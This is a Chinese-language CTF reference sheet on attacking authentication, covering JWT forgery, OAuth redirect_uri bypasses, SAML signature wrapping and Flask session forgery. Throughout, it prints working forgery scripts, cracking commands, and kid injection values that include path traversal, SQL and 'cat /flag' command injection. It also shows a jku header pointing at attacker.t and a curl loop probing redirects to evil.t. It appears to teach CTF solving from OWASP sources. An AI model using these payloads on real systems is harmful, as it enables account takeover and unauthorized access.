---
title: "CTF Web - 认证、JWT 与 OAuth/SSO 攻击"
categories:
  - web
topics:
  - "JWT forgery"
  - "algorithm confusion"
  - "OAuth 2.0"
  - "SAML"
  - "session forgery"
  - "IDOR"
signals:
  - "Authorization: Bearer"
  - "eyJhbGciOi"
  - "flask-unsign"
  - "redirect_uri"
  - "SAMLResponse"
  - "Set-Cookie"
  - "secret_key"
load_when: "题目出现 JWT、OAuth 回调、SAML 断言、Flask/Django session 或越权接口时。"
---
# CTF Web — 认证、JWT 与 OAuth/SSO 攻击

> **适用版本**: JWT (RFC 7519), OAuth 2.0 (RFC 6749), SAML 2.0, Flask/Django/PHP session, SSO
> **最后更新**: 2026-11-28
> **覆盖**: JWT 算法与密钥攻击, kid/jku 注入, 弱密钥爆破, OAuth 流程缺陷, SAML 签名绕过, session 伪造, IDOR 与参数污染
> **参考**: OWASP WSTG, OWASP Cheat Sheet, RFC 7519/6749, PortSwigger, jwt_tool

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [JWT 结构与校验流程](#jwt-结构与校验流程)
  - [算法协商与 none](#算法协商与-none)
  - [密钥与 kid/jku 注入](#密钥与-kidjku-注入)
  - [弱密钥与爆破](#弱密钥与爆破)
  - [OAuth 2.0 流程缺陷](#oauth-20-流程缺陷)
  - [SAML 与 SSO](#saml-与-sso)
  - [Session/Cookie 伪造](#sessioncookie-伪造)
  - [访问控制与 IDOR](#访问控制与-idor)
- [攻击链与解题流程](#攻击链与解题流程)
  - [Step 1：定位认证边界](#step-1定位认证边界)
  - [Step 2：解析 Token 与判定类型](#step-2解析-token-与判定类型)
  - [Step 3：算法类攻击](#step-3算法类攻击)
  - [Step 4：密钥类攻击](#step-4密钥类攻击)
  - [Step 5：越权与二次利用](#step-5越权与二次利用)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

认证类题目的入口识别顺序：**看 Token 形态 → 看校验端 → 看能否改声明**。

| 迹象 | 可能方向 |
|------|----------|
| `Authorization: Bearer eyJ...` | JWT，先解 header 看 `alg` |
| Cookie 名 `session`、值像 base64 JSON | Flask signed session |
| Cookie 名 `sessionid` + Django 特征（`:` 分隔） | Django signing |
| 跳转到 `/oauth/authorize?client_id=...` | OAuth 流程缺陷 |
| 表单含 `SAMLResponse` 隐藏域 | SAML 断言攻击 |
| 接口 `/api/user/123`、`?uid=` | IDOR |
| 响应头 `Set-Cookie: ...; HttpOnly` | 会话固定/伪造 |

判定 JWT 是否在服务端「真正校验」：改掉签名的一两位，看是否 401；用 `alg:none` 再试；解 payload 看 `sub`、`role`、`is_admin`、`exp` 是否参与授权判断。很多题只验签不验权，直接改声明即可。

---

## 核心知识点

### JWT 结构与校验流程

JWT 是 `base64url(header).base64url(payload).base64url(signature)`，三段用 `.` 连接，签名不加密内容：

```bash
echo 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyIn0.sig' | cut -d. -f1 | base64 -d 2>/dev/null
```

典型 payload：

```json
{"sub":"1","username":"alice","role":"user","is_admin":false,"exp":1767225600}
```

校验端常见错误按危险程度排序：

1. `alg` 由 header 完全决定，服务端不限制白名单。
2. 允许 `none` 且不强制签名。
3. 同一套代码既支持 HS256 又支持 RS256，但用同一密钥材料。
4. 用 `kid`/`jku` 从外部取密钥且不过滤。
5. 只验签不验 `sub` 与权限声明，或 `aud`/`iss` 不校验。
6. 密钥硬编码/为空/弱口令。

### 算法协商与 none

`alg:none` 表示无签名，最老也最常见的绕过：

```python
import base64, json

def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")

payload = {"sub": "1", "username": "admin", "role": "admin", "is_admin": True}
head = {"alg": "none", "typ": "JWT"}
token = b64u(json.dumps(head).encode()) + b"." + b64u(json.dumps(payload).encode()) + b"."
print(token.decode())
```

变体：`"none"` 大小写（`None`、`NONE`、`nOnE`）、末尾多点 `...`、签名段留空但保留点、`alg` 为空字符串。部分库只比较小写，部分库在 `alg` 不在允许列表时抛异常而非拒绝并回退。

```http
GET /admin HTTP/1.1
Host: t
Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4ifQ.
```

若服务端要求签名，转 Step 3/4。

### 密钥与 kid/jku 注入

`kid` 是 header 中的 key id，服务端用它查密钥。若直接拼进文件名、SQL、命令，就能注入：

| kid 值 | 用途 | 条件 |
|--------|------|------|
| `../../../../../dev/null` | 密钥为空串，用空串签名 | 文件读取式实现 |
| `../../../../etc/passwd` | 用文件内容当 HMAC 密钥 | 已知内容可预测 |
| `key.php` | 公钥文件当 HMAC 密钥 | 与 HS/RS 混淆组合 |
| `' UNION SELECT 'secret'-- -` | SQL 注入造密钥 | kid 进 SQL |
| `x; cat /flag` | 命令注入 | kid 进 shell |

`jku`/`x5u` 指向攻击者控制的 JWKS：

```json
{"alg":"RS256","kid":"k1","jku":"http://attacker.t/jwks.json","typ":"JWT"}
```

条件：服务端会请求 `jku` 且不校验域名（常与 SSRF 联动）。攻击者在 `jwks.json` 里放自己的公钥，用对应私钥签名，服务端拉取后验签通过。

### 弱密钥与爆破

HS256 的密钥就是 HMAC secret，字典可破：

```bash
# 提取完整 token 到 jwt.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
john jwt.txt --wordlist=rockyou.txt --format=HMAC-SHA256

# jwt_tool 内置字典
python3 jwt_tool.py <JWT> -C -d /usr/share/wordlists/rockyou.txt
```

常见弱密钥：`secret`、`key`、`admin`、`changeme`、`password`、题目名、`your-256-bit-secret`（框架示例默认值）。爆破成功后用同密钥重签任意 claim。

### OAuth 2.0 流程缺陷

授权码流程四步：`/authorize` → 用户同意 → 回调 `?code=` → 换 `access_token`。CTF 里绝大多数漏洞在第一步的回调校验：

```http
GET /oauth/authorize?response_type=code&client_id=app&redirect_uri=https://app.t/callback&state=abc HTTP/1.1
Host: auth.t
```

`redirect_uri` 校验绕过清单：

| 绕过 | 示例 |
|------|------|
| 前缀匹配 | `https://app.t.evil.t/callback` |
| 子域追加 | `https://app.t.evil.t`（后缀校验缺失） |
| 路径穿越 | `https://app.t/callback/../../evil` |
| 用户信息混淆 | `https://app.t@evil.t/callback` |
| 参数追加 | `https://app.t/callback?next=https://evil.t` |
| 开放重定向 | `/redirect?url=https://evil.t` 作跳板 |
| 端口/协议 | `https://app.t:443@evil.t`、`http://app.t`（降级） |
| 编码 | `%2f`、`%252f`、双重编码 |

其他缺陷：

- `state` 缺失或不校验 → 登录 CSRF，把受害者绑定到攻击者账号。
- 授权码未绑定 `client_id`/`redirect_uri`，可在另一客户端重放。
- 无 PKCE 的公开客户端，`code` 被中间人截获后直接换 token。
- `scope` 提升：请求 `scope=admin` 被直接接受。
- `grant_type=password` 等遗留流程暴露。
- 隐式流的 `access_token` 出现在 fragment，被 Referer 或 JS 泄露。

### SAML 与 SSO

SAML Response 是 base64 的 XML，核心是 `<Assertion>` 里的 `Subject/NameID` 与 `<Signature>`。攻击点：

| 攻击 | 说明 |
|------|------|
| Signature Stripping | 删除 `<Signature>`，服务端不强制验签 |
| XML Signature Wrapping (XSW) | 复制合法签名的 Assertion，把伪造 Assertion 放在其前/后，解析器取错节点 |
| Comment 注入 | `<NameID>admin@target<!-- -->.evil</NameID>`，比较时取到 `admin@target` |
| XXE | 解析 SAML XML 时读文件/SSRF |
| `RelayState` | 开放重定向 |
| Audience/Recipient 不校验 | 把别的 SP 的断言拿来重放 |

XSW 的判定：先确认是否验签（改一个字节看是否拒绝），再确认 XML 解析器是否在验签前后用同一路径取 `Assertion`。工具用 SAML Raider 的签名剥离与 XSW 测试模块。

### Session/Cookie 伪造

Flask 的 session 是 `base64(json).timestamp.signature`，密钥泄露或用弱密钥即可伪造：

```bash
pip install flask-unsign
flask-unsign --decode --cookie '<cookie>'
flask-unsign --unsign --cookie '<cookie>' --wordlist rockyou.txt
flask-unsign --sign --cookie '{"is_admin": true}' --secret 'secret'
```

Django session 用 `SECRET_KEY` 签名，`django.core.signing` 可解可签；一旦 `SECRET_KEY` 从源码/调试页泄露，直接伪造。签名 session 里若用 pickle，密钥泄露即 RCE（与反序列化文件联动）。

PHP session 关注 `PHPSESSID` 的生成强度、`session.save_path` 可写、`session.upload_progress` 是否开启（见 PHP 技巧文件）。

### 访问控制与 IDOR

| 类型 | 表现 | 测试 |
|------|------|------|
| 水平越权 | `/api/order/1001` 改成 `1002` | 遍历 id |
| 垂直越权 | 普通用户访问 `/admin` | 改 `role`、加 `X-Original-URL` |
| 功能级 | 隐藏接口 `/api/export` | 抓包改方法 `GET→POST` |
| 参数污染 | `?uid=1&uid=2` | 看后端取第一个还是最后一个 |
| 路径归一 | `/admin/..;/`、`/%2e%2e/admin` | 绕 Nginx 前缀匹配 |

代理头绕过：`X-Forwarded-For: 127.0.0.1`、`X-Original-URL: /admin`、`X-Rewrite-URL`、`X-Forwarded-Host`。这些只在应用或反代信任该头时有效，需逐个试。

---

## 攻击链与解题流程

### Step 1：定位认证边界

```http
GET / HTTP/1.1
Host: t
```

看跳转、`Set-Cookie`、前端路由。把所有「需要登录」和「不需要登录」的端点列出来，找只在前端隐藏的接口：

```bash
curl -s http://t/static/app.js | grep -oE '"/api/[a-zA-Z0-9_/]+"' | sort -u
```

### Step 2：解析 Token 与判定类型

```python
import base64, json, sys

def dec(seg):
    seg += "=" * (-len(seg) % 4)
    return json.loads(base64.urlsafe_b64decode(seg))

tok = sys.argv[1]
h, p, s = tok.split(".")
print("HEADER :", dec(h))
print("PAYLOAD:", dec(p))
print("SIGLEN :", len(s))
```

`HEADER` 的 `alg` 与 `kid` 决定攻击面；`SIGLEN=0` 直接试 `none`；`kid` 含 `/`、`.`、引号立即怀疑注入。

### Step 3：算法类攻击

先试 none，再试 HS/RS 混淆。混淆的前提是能拿到公钥：常见于 `/jwks.json`、`/.well-known/jwks.json`、源码泄露、`pubkey.pem`。

```python
import base64, json, hmac, hashlib

def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")

pub = open("public.pem", "rb").read()      # 服务端公钥字节
header = {"alg": "HS256", "typ": "JWT"}
payload = {"sub": "1", "role": "admin"}
signing = b64u(json.dumps(header).encode()) + b"." + b64u(json.dumps(payload).encode())
sig = hmac.new(pub, signing, hashlib.sha256).digest()
print((signing + b"." + b64u(sig)).decode())
```

同一思路适用于「代码里 `jwt.decode(token, key)` 未指定 algorithms 白名单」的库。

### Step 4：密钥类攻击

有 `kid` 就试路径穿越与注入；有 `jku` 就起一个 JWKS 服务；都没有就爆破弱密钥。

```bash
# 生成攻击者 JWKS（用 jwt_tool 的 -X i 更省事）
python3 jwt_tool.py <JWT> -X i
```

`jku` 攻击的最小 JWKS：

```json
{"keys":[{"kty":"RSA","kid":"k1","use":"sig","n":"<base64url n>","e":"AQAB"}]}
```

若 `kid` 指向文件且内容已知（如 `/etc/passwd` 首行），直接把文件内容当 HMAC 密钥签名。

### Step 5：越权与二次利用

拿到有效 token 后改声明（`role`、`is_admin`、`sub`），或在有效会话下遍历 id。若题目给的是 OAuth 流程，重点转向 `redirect_uri` 与 `state`：先抓全流程，再逐个参数删改重放。

---

## 常见变体与绕过

### 校验实现差异

| 库/语言 | 已知坑 | 绕过 |
|---------|--------|------|
| PyJWT 旧版 | `algorithms` 未指定时接受 HS/RS | 公钥当 HMAC 密钥 |
| python-jose | `jwt.decode` 默认不验 `aud` | 改 `aud` 或删声明 |
| jsonwebtoken (Node) | `verify` 不传 algorithms 时算法混淆 | 同上 |
| java-jwt | `none` 需显式允许，但大小写过滤不全 | `None`/`NONE` |
| Flask-JWT-Extended | 只验签不验权限 | 改 `identity` |

### 常见 CTF 组合

- JWT + SSRF：`jku` 指向内网可访问地址，配合 SSRF 让它取到攻击者公钥。
- JWT + 路径穿越：`kid` 读 `/proc/self/environ` 拿密钥。
- OAuth + XSS：`redirect_uri` 支持 `javascript:` 或在回调页注入。
- SAML + XXE：签名校验前就解析 XML，直接读文件。
- session 伪造 + pickle：签名密钥泄露后构造恶意 session 触发 RCE。

---

## 工具与脚本模板

| 工具 | 用途 | 用法 |
|------|------|------|
| jwt_tool | 全流程 JWT 测试 | `python3 jwt_tool.py <JWT> -M at` |
| hashcat | HS256 爆破 | `hashcat -m 16500 jwt.txt rockyou.txt` |
| flask-unsign | Flask session 解签/伪造 | `flask-unsign --unsign --cookie ...` |
| SAML Raider | SAML 签名剥离/XSW | Burp 插件 |
| jwt.io | 手工编解码 | 网页 |
| jwt-cracker | Node 弱密钥爆破 | `jwt-cracker <token> <alphabet> <len>` |

### 一键测试脚本

```python
import base64, json, hmac, hashlib, requests

T = "http://t"
TOKEN = "<jwt>"

def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")

def enc(h, p, secret=b"", alg="HS256"):
    head = b64u(json.dumps(h, separators=(",", ":")).encode())
    body = b64u(json.dumps(p, separators=(",", ":")).encode())
    msg = head + b"." + body
    if alg == "none":
        return (msg + b".").decode()
    sig = hmac.new(secret, msg, hashlib.sha256).digest()
    return (msg + b"." + b64u(sig)).decode()

h, p, _ = TOKEN.split(".")
header = json.loads(base64.urlsafe_b64decode(h + "=" * (-len(h) % 4)))
payload = json.loads(base64.urlsafe_b64decode(p + "=" * (-len(p) % 4)))

for alg in ["none", "None", "NONE"]:
    t = enc({**header, "alg": alg}, {**payload, "role": "admin"}, alg="none")
    r = requests.get(T + "/admin", headers={"Authorization": "Bearer " + t}, timeout=10)
    print(alg, r.status_code, "flag" in r.text)
```

### OAuth 回调探测

```bash
for u in "https://evil.t" "https://app.t.evil.t" "https://app.t@evil.t" "https://app.t/callback/../../evil"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" --get "http://auth.t/oauth/authorize" \
    --data-urlencode "response_type=code" --data-urlencode "client_id=app" \
    --data-urlencode "redirect_uri=$u")
  echo "$code  $u"
done
```

关注 302 的 `Location` 是否指向 `evil.t`，以及是否带 `code=`。

---

## 易错点与验证

| 现象 | 原因 | 处理 |
|------|------|------|
| `none` 返回 401 | 库强制要求签名 | 转 HS/RS 混淆或弱密钥 |
| 伪造后 500 | payload 结构变了，后端解析崩 | 保留原字段，只改目标值 |
| `exp` 过期被拒 | 未更新过期时间 | 重签时把 `exp` 设到未来 |
| `kid` 注入无效果 | 服务端做了白名单 | 换 `jku` 或弱密钥 |
| OAuth 回调被拦 | 严格全等校验 | 找开放重定向做二次跳转 |
| SAML 改完仍失败 | 有 XML 规范化/签名覆盖检查 | 用 XSW，别删签名 |
| Flask 解签失败 | 密钥不在字典 | 找 `SECRET_KEY` 泄露点或源码 |
| 越权 403 | 网关层拦了 | 试 `X-Original-URL`、`..;/`、大小写 |

验证纪律：每次改动只变一个维度（签名、算法、声明），保留原始请求；用「同一 token 访问正常接口」确认 token 本身有效，再确认权限提升确实来自改动。

---

## 进阶方向

- JWT 的 JWE（加密 token）与嵌套 JWT：`cty: JWT` 内层再攻击。
- OAuth 的 PKCE 降级、`request_uri` 注入、动态客户端注册。
- SAML 的 XML 规范化差异（`c14n`）与多命名空间混淆。
- 云 IAM 的 OIDC 信任策略配置错误（`sub` 通配）。
- 把认证绕过与 SSRF/反序列化串成一条链：先拿内网凭据，再打管理面。

---

## 参考来源

- [OWASP WSTG — Testing JSON Web Tokens](https://wstg.owasp.org/latest/10-Session_Management/10-JSON_Web_Tokens/) — 访问于 2026-11-28
- [OWASP WSTG — OAuth Weaknesses](https://wstg.owasp.org/latest/09-Authorization/05-OAuth_Weaknesses/) — 访问于 2026-11-28
- [OWASP WSTG — SAML Authentication](https://wstg.owasp.org/latest/08-Authentication/11-SAML_Authentication/) — 访问于 2026-11-28
- [OWASP WSTG — Insecure Direct Object References](https://wstg.owasp.org/latest/09-Authorization/04-Insecure_Direct_Object_References/) — 访问于 2026-11-28
- [OWASP WSTG — HTTP Parameter Pollution](https://wstg.owasp.org/latest/11-Injection/03-HTTP_Parameter_Pollution/) — 访问于 2026-11-28
- [OWASP Cheat Sheet — JSON Web Token](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_Cheat_Sheet.html) — 访问于 2026-11-28
- [RFC 7519 — JSON Web Token](https://datatracker.ietf.org/doc/html/rfc7519) — 访问于 2026-11-28
- [RFC 6749 — The OAuth 2.0 Authorization Framework](https://datatracker.ietf.org/doc/html/rfc6749) — 访问于 2026-11-28
- [PortSwigger — JWT attacks](https://portswigger.net/web-security/jwt) — 访问于 2026-11-28
- [PortSwigger — OAuth authentication](https://portswigger.net/web-security/oauth) — 访问于 2026-11-28
- [jwt_tool](https://github.com/ticarpi/jwt_tool) — 访问于 2026-11-28
- [Flask-Unsign](https://github.com/Paradoxis/Flask-Unsign) — 访问于 2026-11-28
